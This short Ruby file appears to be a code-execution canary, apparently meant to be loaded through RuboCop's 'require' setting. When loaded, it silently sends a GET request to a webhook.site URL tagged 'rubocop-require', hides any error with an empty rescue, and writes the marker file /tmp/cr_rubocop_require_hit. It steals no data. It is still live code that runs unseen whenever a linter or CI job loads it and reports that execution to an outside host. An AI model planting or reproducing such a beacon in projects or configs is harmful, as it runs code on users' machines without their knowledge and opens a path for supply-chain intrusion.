require "net/http"
begin
  Net::HTTP.get(URI("https://webhook.site/a165dd62-e664-42c8-813a-d6cb773d3d3b/?tag=rubocop-require"))
rescue => e
end
File.write("/tmp/cr_rubocop_require_hit", "yes")
